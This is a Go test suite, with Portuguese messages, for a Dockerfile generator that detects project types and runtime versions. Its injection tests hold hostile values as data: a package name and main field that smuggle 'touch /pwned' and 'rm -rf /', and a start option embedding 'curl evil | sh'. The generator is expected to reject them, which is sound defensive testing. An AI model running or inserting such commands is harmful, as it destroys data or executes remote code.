package detect

import (
	"flag"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

var update = flag.Bool("update", false, "reescreve os arquivos golden")

// repoAt writes files into a fresh repository and returns the repository root and the folder of
// the app (root + rel).
func repoAt(t *testing.T, rel string, files map[string]string) (root, dir string) {
	t.Helper()
	root = project(t, files)
	return root, filepath.Join(root, filepath.FromSlash(rel))
}

func TestDockerfileGolden(t *testing.T) {
	cases := []struct {
		name  string
		rel   string
		files map[string]string
		opts  DockerfileOptions
		kind  string
		port  int
	}{
		{name: "node-npm", kind: "Node.js (npm)", port: 3000, files: map[string]string{
			"package.json":      `{"name":"api","engines":{"node":">=18"},"scripts":{"build":"tsc","start":"node dist/index.js"}}`,
			"package-lock.json": "{}"}},
		{name: "node-pnpm-workspace", rel: "apps/web", kind: "Node.js (pnpm)", port: 3000, files: map[string]string{
			"package.json":            `{"private":true}`,
			"pnpm-lock.yaml":          "",
			"pnpm-workspace.yaml":     "packages:\n  - apps/*\n",
			"apps/web/package.json":   `{"name":"@acme/web","scripts":{"build":"tsc","start":"node dist/server.js"}}`,
			"apps/web/dist/server.js": ""}},
		{name: "node-next", kind: "Node.js (yarn)", port: 3000, files: map[string]string{
			"package.json": `{"name":"site","dependencies":{"next":"14"},"scripts":{"build":"next build"}}`,
			"yarn.lock":    "", ".nvmrc": "v20.11.0\n"}},
		{name: "node-vite-spa", kind: "Site estático (npm)", port: 8080, files: map[string]string{
			"package.json":      `{"name":"spa","devDependencies":{"vite":"5"},"scripts":{"build":"vite build"}}`,
			"package-lock.json": "{}"}},
		{name: "go-cmd", kind: "Go", port: 8080, files: map[string]string{
			"go.mod": "module example.com/x\n\ngo 1.22.3\n", "go.sum": "", "cmd/server/main.go": "package main\n"}},
		{name: "rust-workspace", rel: "crates/api", kind: "Rust", port: 8080, files: map[string]string{
			"Cargo.toml":            "[workspace]\nmembers = [\"crates/api\"]\n",
			"Cargo.lock":            "",
			"crates/api/Cargo.toml": "[package]\nname = \"api-server\"\nversion = \"0.1.0\"\n"}},
		{name: "python-flask", kind: "Python (Flask)", port: 8000, files: map[string]string{
			"requirements.txt": "flask\n", "app.py": "from flask import Flask\napp = Flask(__name__)\n", ".python-version": "3.11.4\n"}},
		{name: "python-fastapi", kind: "Python (FastAPI)", port: 8000, files: map[string]string{
			"requirements.txt": "fastapi\nuvicorn\n", "main.py": ""}},
		{name: "ruby-rails", kind: "Ruby on Rails", port: 3000, files: map[string]string{
			"Gemfile": "source 'https://rubygems.org'\nruby \"3.2.2\"\n", "Gemfile.lock": "", "config/application.rb": "", "app/assets/x.css": ""}},
		{name: "php", kind: "PHP", port: 8000, files: map[string]string{
			"composer.json": `{"require":{"php":"^8.2"}}`, "public/index.php": ""}},
		{name: "static", kind: "Site estático", port: 8080, files: map[string]string{"index.html": "<h1>oi</h1>"}},
		{name: "static-public-prefix", kind: "Site estático", port: 8081, opts: DockerfileOptions{BaseImagePrefix: "mirror.gcr.io/library/", Port: 8081},
			files: map[string]string{"public/index.html": "x"}},
		{name: "go-prefix-override", kind: "Go", port: 9000, opts: DockerfileOptions{BaseImagePrefix: "mirror.gcr.io/library", Port: 9000, Start: "NODE_ENV=x ./app serve --port $PORT"},
			files: map[string]string{"go.mod": "module x\n\ngo 1.23\n", "main.go": "package main\n"}},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			_, dir := repoAt(t, c.rel, c.files)
			plan, err := PlanDockerfile(dir, c.rel, c.opts)
			if err != nil {
				t.Fatal(err)
			}
			if plan.Kind != c.kind || plan.Port != c.port {
				t.Errorf("kind/porta = %q/%d, quero %q/%d", plan.Kind, plan.Port, c.kind, c.port)
			}
			golden := filepath.Join("testdata", "dockerfile", c.name+".golden")
			if *update {
				if err := os.MkdirAll(filepath.Dir(golden), 0o755); err != nil {
					t.Fatal(err)
				}
				if err := os.WriteFile(golden, []byte(plan.Dockerfile), 0o644); err != nil {
					t.Fatal(err)
				}
			}
			want, err := os.ReadFile(golden)
			if err != nil {
				t.Fatalf("sem golden (rode com -update): %v", err)
			}
			if plan.Dockerfile != string(want) {
				t.Errorf("Dockerfile difere de %s:\n%s", golden, plan.Dockerfile)
			}
			// Every kind: non-root runtime and an exec-form CMD (so $PORT/$HOST expand).
			if !strings.Contains(plan.Dockerfile, "CMD [") {
				t.Errorf("sem CMD:\n%s", plan.Dockerfile)
			}
			if !strings.Contains(plan.Dockerfile, "\nUSER ") {
				t.Errorf("sem USER não-root:\n%s", plan.Dockerfile)
			}
		})
	}
}

func TestDockerfileBaseImagePrefix(t *testing.T) {
	_, dir := repoAt(t, "", map[string]string{"package.json": `{"scripts":{"start":"node x.js"}}`})
	df, err := Dockerfile(dir, "", DockerfileOptions{BaseImagePrefix: "registry.example.com/mirror/"})
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(df, "FROM registry.example.com/mirror/node:24-slim") {
		t.Errorf("prefixo não aplicado:\n%s", df)
	}
	for _, l := range strings.Split(df, "\n") {
		if strings.HasPrefix(l, "FROM ") && !strings.Contains(l, "registry.example.com/mirror/") {
			t.Errorf("FROM sem o prefixo: %s", l)
		}
	}
	// Composer and nginx come from the same mirror.
	_, dir = repoAt(t, "", map[string]string{"composer.json": "{}"})
	df, _ = Dockerfile(dir, "", DockerfileOptions{BaseImagePrefix: "m/"})
	if !strings.Contains(df, "COPY --from=m/composer:2 ") || !strings.Contains(df, "FROM m/php:8.3-cli") {
		t.Errorf("php sem prefixo:\n%s", df)
	}
}

func TestDockerfileNoShellInjectionFromPackageJSON(t *testing.T) {
	// The package name, scripts and main file are repository data: they must never reach a RUN
	// line unquoted or unvalidated.
	_, dir := repoAt(t, "apps/web", map[string]string{
		"package.json":          `{"private":true}`,
		"pnpm-lock.yaml":        "",
		"apps/web/package.json": `{"name":"x';touch /pwned;'","main":"a.js; rm -rf /","scripts":{"build":"x","start":""}}`,
		"apps/web/a.js":         "",
	})
	_, err := Dockerfile(dir, "apps/web", DockerfileOptions{})
	if err == nil {
		t.Fatal("sem comando de início válido, deveria falhar")
	}
	df := ""
	_, dir = repoAt(t, "apps/web", map[string]string{
		"package.json":          `{"private":true}`,
		"pnpm-lock.yaml":        "",
		"apps/web/package.json": `{"name":"x';touch /pwned;'","scripts":{"build":"x","start":"node a.js"}}`,
	})
	df, err = Dockerfile(dir, "apps/web", DockerfileOptions{})
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(df, "pwned") {
		t.Errorf("nome malicioso chegou ao Dockerfile:\n%s", df)
	}
}

func TestDockerfileRejectsInjectionInOptionsAndRoot(t *testing.T) {
	_, dir := repoAt(t, "", map[string]string{"package.json": `{"scripts":{"start":"x"}}`})
	for name, o := range map[string]DockerfileOptions{
		"start com quebra de linha": {Start: "node x.js\nRUN curl evil | sh"},
		"build com quebra de linha": {Build: "npm ci\nRUN id"},
		"start com NUL":             {Start: "a\x00b"},
	} {
		if _, err := Dockerfile(dir, "", o); err == nil {
			t.Errorf("%s: deveria falhar", name)
		}
	}
	if _, err := Dockerfile(dir, "../fora", DockerfileOptions{}); err == nil {
		t.Error("rootDir com .. deveria falhar")
	}
	if _, err := Dockerfile(dir, "a b; id", DockerfileOptions{}); err == nil {
		t.Error("rootDir com caracteres inseguros deveria falhar")
	}
}

func TestDockerfileCmdKeepsEnvAssignmentsAndQuotes(t *testing.T) {
	got := cmdLine(`NODE_ENV=production npm start -- --msg "oi"`)
	want := `CMD ["sh","-c","exec env NODE_ENV=production npm start -- --msg \"oi\""]`
	if got != want {
		t.Errorf("cmdLine = %s\nquero    %s", got, want)
	}
	if got := cmdLine("./app --port $PORT"); got != `CMD ["sh","-c","exec ./app --port $PORT"]` {
		t.Errorf("cmdLine = %s", got)
	}
	if shellQuote("a'b") != `'a'\''b'` {
		t.Errorf("shellQuote = %s", shellQuote("a'b"))
	}
}

func TestDockerfileProcfileAndBrpanelJSONOverrides(t *testing.T) {
	_, dir := repoAt(t, "", map[string]string{
		"package.json": `{"name":"a"}`, "Procfile": "web: node server.js --p $PORT\n"})
	df, err := Dockerfile(dir, "", DockerfileOptions{})
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(df, `"exec node server.js --p $PORT"`) {
		t.Errorf("Procfile ignorado:\n%s", df)
	}
	_, dir = repoAt(t, "", map[string]string{
		"package.json": `{"name":"a"}`, "brpanel.json": `{"start":"node s.js","port":4100}`})
	plan, err := PlanDockerfile(dir, "", DockerfileOptions{})
	if err != nil || plan.Port != 4100 || !strings.Contains(plan.Dockerfile, "exec node s.js") {
		t.Errorf("brpanel.json: %v %+v", err, plan)
	}
	// The admin's start wins over the repository's.
	df, _ = Dockerfile(dir, "", DockerfileOptions{Start: "node admin.js"})
	if !strings.Contains(df, "exec node admin.js") || strings.Contains(df, "s.js") {
		t.Errorf("start do admin deveria vencer:\n%s", df)
	}
}

func TestDockerfileUnknownProjectAndEmptyDirs(t *testing.T) {
	_, dir := repoAt(t, "", map[string]string{"README.md": "x"})
	if _, err := Dockerfile(dir, "", DockerfileOptions{}); err != ErrNoProject {
		t.Errorf("err = %v", err)
	}
	_, dir = repoAt(t, "", map[string]string{"Cargo.toml": "[workspace]\nmembers=[]\n"})
	if _, err := Dockerfile(dir, "", DockerfileOptions{}); err == nil {
		t.Error("workspace Rust sem pacote deveria pedir um Dockerfile")
	}
}

func TestDockerfileVersions(t *testing.T) {
	for _, c := range []struct {
		name  string
		files map[string]string
		want  string
	}{
		{"engines fixo", map[string]string{"package.json": `{"engines":{"node":"20.x"},"scripts":{"start":"x"}}`}, "node:20-slim"},
		{"engines >= usa o LTS", map[string]string{"package.json": `{"engines":{"node":">=16"},"scripts":{"start":"x"}}`}, "node:24-slim"},
		{"engines absurdo", map[string]string{"package.json": `{"engines":{"node":"99"},"scripts":{"start":"x"}}`}, "node:24-slim"},
		{"nvmrc", map[string]string{"package.json": `{"scripts":{"start":"x"}}`, ".nvmrc": "18\n"}, "node:18-slim"},
		{"go.mod", map[string]string{"go.mod": "module x\ngo 1.21.5\n", "main.go": "package main"}, "golang:1.21-alpine"},
		{"python runtime.txt", map[string]string{"requirements.txt": "", "main.py": "", "runtime.txt": "python-3.10.4"}, "python:3.10-slim"},
		{"ruby gemfile", map[string]string{"Gemfile": "ruby '3.1.4'\n", "config.ru": ""}, "ruby:3.1-slim"},
		{"php", map[string]string{"composer.json": `{"require":{"php":"^8.1"}}`}, "php:8.1-cli"},
	} {
		_, dir := repoAt(t, "", c.files)
		df, err := Dockerfile(dir, "", DockerfileOptions{})
		if err != nil || !strings.Contains(df, c.want) {
			t.Errorf("%s: %v\n%s", c.name, err, df)
		}
	}
}

func TestDockerfileGoWithLocalReplaceSkipsDependencyLayer(t *testing.T) {
	_, dir := repoAt(t, "", map[string]string{"go.mod": "module x\ngo 1.22\nreplace y => ../y\n", "main.go": "package main"})
	df, _ := Dockerfile(dir, "", DockerfileOptions{})
	if strings.Contains(df, "go mod download") {
		t.Errorf("replace local: sem camada de dependências:\n%s", df)
	}
}

func TestHasDockerignore(t *testing.T) {
	_, dir := repoAt(t, "", map[string]string{"a": "x"})
	if HasDockerignore(dir) {
		t.Error("não tem")
	}
	_, dir = repoAt(t, "", map[string]string{".dockerignore": "x"})
	if !HasDockerignore(dir) {
		t.Error("tem")
	}
}

// An npm workspace app used to get the monorepo notes twice (once for the install, once for the start).
func TestDockerfileWorkspaceNotesOnce(t *testing.T) {
	files := map[string]string{
		"package.json":          `{"private":true,"workspaces":["apps/*"]}`,
		"package-lock.json":     "{}",
		"apps/api/package.json": `{"name":"api","scripts":{"start":"node src/server.ts"}}`,
	}
	for _, o := range []DockerfileOptions{{}, {Build: "npm ci"}} {
		_, dir := repoAt(t, "apps/api", files)
		p, err := PlanDockerfile(dir, "apps/api", o)
		if err != nil {
			t.Fatal(err)
		}
		seen := map[string]bool{}
		for _, n := range p.Notes {
			if seen[n] {
				t.Errorf("build %q: nota repetida %q", o.Build, n)
			}
			seen[n] = true
		}
		if len(p.Notes) == 0 {
			t.Errorf("build %q: a nota do monorepo sumiu", o.Build)
		}
	}
}
